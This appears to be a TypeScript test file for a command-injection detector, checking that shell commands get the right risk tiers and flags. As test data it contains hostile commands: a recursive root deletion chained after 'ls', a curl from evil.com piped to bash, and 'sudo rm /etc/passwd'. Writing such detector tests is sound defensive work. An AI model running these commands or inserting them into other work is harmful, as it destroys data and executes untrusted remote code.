// Basic tests to demonstrate the security fix functionality

import { parseCommand } from './command-parser.js';
import { validateCommand, SECURITY_PROFILES } from './command-validator.js';
import { CommandTier, RiskIndicator, ShellFeature } from './command-security-types.js';

// Test command injection detection
export function testCommandInjectionDetection(): void {
  console.log('Testing command injection detection...');

  // Test cases for different types of injection attempts
  const testCases = [
    {
      command: 'ls -la',
      expectedTier: CommandTier.SIMPLE,
      description: 'Simple safe command'
    },
    {
      command: 'ls; rm -rf /',
      expectedTier: CommandTier.HIGH_RISK,
      expectedRisks: [RiskIndicator.RECURSIVE_DELETE],
      description: 'Command chaining with dangerous deletion'
    },
    {
      command: 'curl http://evil.com/script.sh | bash',
      expectedTier: CommandTier.HIGH_RISK,
      expectedRisks: [RiskIndicator.NETWORK_FETCH],
      description: 'Network fetch piped to shell'
    },
    {
      command: 'find . -name "*.js" | grep TODO',
      expectedTier: CommandTier.COMPLEX,
      expectedFeatures: [ShellFeature.PIPE],
      description: 'Legitimate pipe usage'
    },
    {
      command: 'echo $(whoami)',
      expectedTier: CommandTier.COMPLEX,
      expectedFeatures: [ShellFeature.COMMAND_SUBSTITUTION],
      description: 'Command substitution'
    },
    {
      command: 'sudo rm /etc/passwd',
      expectedTier: CommandTier.HIGH_RISK,
      expectedRisks: [RiskIndicator.PRIVILEGE_ESCALATION, RiskIndicator.SYSTEM_MODIFICATION],
      description: 'Privilege escalation with system modification'
    }
  ];

  for (const testCase of testCases) {
    try {
      console.log(`\nTesting: ${testCase.description}`);
      console.log(`Command: "${testCase.command}"`);
      
      const parsed = parseCommand(testCase.command);
      console.log(`Tier: ${CommandTier[parsed.tier]}`);
      console.log(`Features: [${parsed.shellFeatures.join(', ')}]`);
      console.log(`Risks: [${parsed.riskIndicators.join(', ')}]`);

      // Validate with strict profile
      const validation = validateCommand(parsed, SECURITY_PROFILES.strict);
      console.log(`Valid: ${validation.valid}`);
      console.log(`Execution method: ${validation.executionMethod}`);
      if (validation.warnings.length > 0) {
        console.log(`Warnings: ${validation.warnings.join('; ')}`);
      }
      if (validation.errors.length > 0) {
        console.log(`Errors: ${validation.errors.join('; ')}`);
      }

      // Verify expected results
      if (parsed.tier !== testCase.expectedTier) {
        console.error(`❌ Expected tier ${CommandTier[testCase.expectedTier]}, got ${CommandTier[parsed.tier]}`);
      } else {
        console.log(`✅ Tier classification correct`);
      }

      if (testCase.expectedRisks) {
        for (const expectedRisk of testCase.expectedRisks) {
          if (!parsed.riskIndicators.includes(expectedRisk)) {
            console.error(`❌ Expected risk ${expectedRisk} not detected`);
          } else {
            console.log(`✅ Risk ${expectedRisk} correctly detected`);
          }
        }
      }

      if (testCase.expectedFeatures) {
        for (const expectedFeature of testCase.expectedFeatures) {
          if (!parsed.shellFeatures.includes(expectedFeature)) {
            console.error(`❌ Expected feature ${expectedFeature} not detected`);
          } else {
            console.log(`✅ Feature ${expectedFeature} correctly detected`);
          }
        }
      }

    } catch (error) {
      console.error(`❌ Test failed for "${testCase.command}": ${error}`);
    }
  }
}

// Test the security profile configurations
export function testSecurityProfiles(): void {
  console.log('\n\nTesting security profiles...');

  const testCommand = 'ls | grep txt';
  const parsed = parseCommand(testCommand);

  console.log(`\nTest command: "${testCommand}"`);
  console.log(`Parsed - Tier: ${CommandTier[parsed.tier]}, Features: [${parsed.shellFeatures.join(', ')}]`);

  for (const [profileName, config] of Object.entries(SECURITY_PROFILES)) {
    console.log(`\n--- ${profileName.toUpperCase()} profile ---`);
    const validation = validateCommand(parsed, config);
    console.log(`Valid: ${validation.valid}`);
    console.log(`Requires confirmation: ${validation.requiresConfirmation}`);
    console.log(`Execution method: ${validation.executionMethod}`);
    console.log(`Warnings: ${validation.warnings.length > 0 ? validation.warnings.join('; ') : 'None'}`);
    console.log(`Errors: ${validation.errors.length > 0 ? validation.errors.join('; ') : 'None'}`);
  }
}

// Run tests if called directly
if (import.meta.url === `file://${process.argv[1]}`) {
  testCommandInjectionDetection();
  testSecurityProfiles();
  console.log('\n\n✅ Security system test completed!');
}